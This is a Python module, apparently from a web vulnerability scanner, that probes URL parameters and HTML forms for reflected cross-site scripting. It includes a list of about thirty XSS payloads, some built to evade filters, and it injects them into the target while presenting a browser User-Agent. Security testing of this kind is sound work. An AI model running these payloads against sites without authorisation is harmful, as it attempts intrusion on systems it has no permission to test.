import requests
from urllib.parse import urljoin, parse_qs, urlparse, urlencode
import html


XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg onload=alert('XSS')>",
    "<body onload=alert('XSS')>",
    "<iframe src=javascript:alert('XSS')>",
    "<input onfocus=alert('XSS') autofocus>",
    "<select onfocus=alert('XSS') autofocus>",
    "<textarea onfocus=alert('XSS') autofocus>",
    "<keygen onfocus=alert('XSS') autofocus>",
    "<video><source onerror=alert('XSS')>",
    "<audio src=x onerror=alert('XSS')>",
    "<marquee onstart=alert('XSS')>",
    "<details open ontoggle=alert('XSS')>",
    "<object data=javascript:alert('XSS')>",
    "<embed src=javascript:alert('XSS')>",
    "javascript:alert('XSS')",
    "<script>alert(String.fromCharCode(88,83,83))</script>",
    "<img src=\"javascript:alert('XSS')\">",
    "<a href=\"javascript:alert('XSS')\">click</a>",
    "<form action=\"javascript:alert('XSS')\"><button>click</button></form>",
    "<style>@import 'javascript:alert(\\'XSS\\')';</style>",
    "<xss style=\"behavior: url(#default#time2)\" onbegin=\"alert('XSS')\">",
    "<math><mtext><table><mglyph><style><img src=x onerror=alert('XSS')>",
    "<script>alert`XSS`</script>",
    "<script>alert&#40;1&#41;</script>",
    "<scr<script>ipt>alert('XSS')</scr</script>ipt>",
    "<img src=\"x\\\" onerror=\\\"alert('XSS')\\\">",
    "<svg><script>alert&#40;1&#41;</script>",
    "<svg><animate onbegin=alert('XSS') attributeName=x dur=1s>",
    "<svg><set onbegin=alert('XSS') attributeName=x dur=1s>",
]


def test_xss(url, forms=None):
    """
    Test URL parameters and forms for XSS vulnerabilities.
    Returns a list of findings.
    """
    findings = []
    
    # Test URL parameters
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    
    if params:
        for param_name in params:
            for payload in XSS_PAYLOADS:
                test_params = dict(params)
                test_params[param_name] = payload
                
                test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(test_params, doseq=True)}"
                
                try:
                    response = requests.get(test_url, timeout=10, headers={
                        "User-Agent": (
                            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                            "AppleWebKit/537.36 (KHTML, like Gecko) "
                            "Chrome/120.0.0.0 Safari/537.36"
                        )
                    })
                    
                    response_text = response.text
                    
                    # Check if payload is reflected without proper encoding
                    if payload in response_text:
                        # Check if it's actually rendered (not encoded)
                        escaped_payload = html.escape(payload)
                        if escaped_payload not in response_text:
                            findings.append({
                                "severity": "High",
                                "issue": f"Reflected XSS vulnerability detected in parameter '{param_name}' - payload reflected without encoding",
                                "url": url,
                                "type": "xss"
                            })
                            break
                    
                    # Check for partial reflection of dangerous tags
                    if "<script>" in response_text or "onerror=" in response_text or "onload=" in response_text:
                        if payload in response_text:
                            findings.append({
                                "severity": "High",
                                "issue": f"Potential XSS vulnerability in parameter '{param_name}' - dangerous tags reflected",
                                "url": url,
                                "type": "xss"
                            })
                            break
                            
                except Exception:
                    pass
    
    # Test forms if provided
    if forms:
        from .forms import extract_form_details, build_form_data
        
        for form in forms:
            form_details = extract_form_details(form, url)
            
            for payload in XSS_PAYLOADS:
                data = build_form_data(form_details, payload)
                
                try:
                    if form_details["method"] == "POST":
                        response = requests.post(
                            form_details["action"],
                            data=data,
                            timeout=10,
                            headers={
                                "User-Agent": (
                                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                                    "AppleWebKit/537.36 (KHTML, like Gecko) "
                                    "Chrome/120.0.0.0 Safari/537.36"
                                )
                            }
                        )
                    else:
                        response = requests.get(
                            form_details["action"],
                            params=data,
                            timeout=10,
                            headers={
                                "User-Agent": (
                                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                                    "AppleWebKit/537.36 (KHTML, like Gecko) "
                                    "Chrome/120.0.0.0 Safari/537.36"
                                )
                            }
                        )
                    
                    response_text = response.text
                    
                    if payload in response_text:
                        escaped_payload = html.escape(payload)
                        if escaped_payload not in response_text:
                            findings.append({
                                "severity": "High",
                                "issue": f"Reflected XSS in form at {form_details['action']} - payload reflected without encoding",
                                "url": url,
                                "type": "xss"
                            })
                            break
                            
                except Exception:
                    pass
    
    return findings